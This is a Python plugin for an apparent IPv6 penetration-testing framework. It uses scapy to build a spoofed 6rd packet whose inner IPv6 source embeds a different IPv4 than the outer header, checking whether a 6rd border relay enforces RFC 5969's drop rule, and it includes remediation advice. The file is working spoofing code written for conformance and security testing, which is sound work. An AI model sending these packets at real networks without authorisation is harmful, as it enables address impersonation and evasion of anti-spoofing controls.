"""6rd source-address mismatch (survey 7.3).

Root cause: in 6rd the IPv6 source address embeds the sender's IPv4 address (after the
6rd prefix). RFC 5969 Sec 9.2 requires a CE and the BR to DROP (and count) any packet
whose embedded IPv4 does not match the outer IPv4 source. An attacker that forges a
mismatch - outer IPv4 source X, but the inner 6rd IPv6 source embedding a different IPv4
Y - is trying to impersonate another 6rd node or evade the embedded-source binding. This
module builds exactly that mismatched packet so you can confirm the 6rd endpoint enforces
the check.
"""
from __future__ import annotations

from ipaddress import IPv4Address, IPv6Address, IPv6Network

from scapy.layers.inet import IP
from scapy.layers.inet6 import ICMPv6EchoRequest, IPv6
from scapy.layers.l2 import Ether

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


def _sixrd_source(prefix: str, ipv4: str) -> str:
    """Embed a full IPv4 into a 6rd IPv6 prefix immediately after the prefix bits."""
    net = IPv6Network(prefix, strict=False)
    shift = 128 - net.prefixlen - 32
    if shift < 0:
        raise ValueError("6rd prefix leaves no room for a 32-bit IPv4")
    return str(IPv6Address(int(net.network_address) | (int(IPv4Address(ipv4)) << shift)))


class SixRDSpoof(AttackPlugin):
    id = "tunnels-6rd-spoof"
    name = "6rd source-address mismatch"
    category = "tunnels"
    aliases = ("6rd-spoof", "sixrd-spoof")
    description = (
        "Send a 6rd packet whose inner IPv6 source embeds an IPv4 that differs from the "
        "outer IPv4 source (RFC 5969 Sec 9.2 says MUST drop) to test endpoint enforcement."
    )
    survey_ref = "7.3"
    rfc_refs = ("RFC 5969 Sec 9.2", "RFC 5969 Sec 12")
    efficacy = (
        "A conformance test: only a 6rd endpoint that forwards a packet whose inner IPv4 "
        "differs from the outer IPv4 is vulnerable (RFC 5969 Sec 9.2 requires drop); a "
        "compliant BR/CE drops it."
    )
    severity = "medium"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("outer-src", "outer (real) IPv4 source", default="203.0.113.9"),
            PluginOption("outer-dst", "outer IPv4 destination (the 6rd BR)", default="192.0.2.1"),
            PluginOption("sixrd-prefix", "the 6rd IPv6 delegated prefix", default="2001:db8::/32"),
            PluginOption("spoof-v4", "the DIFFERENT IPv4 to embed in the inner 6rd source",
                         default="198.51.100.7"),
            PluginOption("inner-dst", "inner IPv6 destination", default="2001:4860:4860::8888"),
            PluginOption("dst-mac", "explicit next-hop MAC (skips ARP resolution)", default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        osrc = ctx.opt("outer-src", "203.0.113.9")
        odst = ctx.opt("outer-dst", "192.0.2.1")
        prefix = ctx.opt("sixrd-prefix", "2001:db8::/32")
        spoof_v4 = ctx.opt("spoof-v4", "198.51.100.7")
        idst = ctx.opt("inner-dst", "2001:4860:4860::8888")

        inner_src = _sixrd_source(prefix, spoof_v4)   # embeds spoof_v4, != outer osrc
        nmac = wire.peer_mac_v4(odst, ctx.interface,
                                sending=ctx.mode.sends_packets, explicit=ctx.opt("dst-mac"))
        return [Ether(src=src_mac, dst=nmac) / IP(src=osrc, dst=odst)
                / IPv6(src=inner_src, dst=idst, hlim=64) / ICMPv6EchoRequest()]

    def remediation(self) -> str:
        return (
            "Enforce RFC 5969 Sec 9.2 at the CE and BR: drop and count packets whose inner "
            "6rd source does not embed the outer IPv4 source; restrict CEs to the known BR."
        )
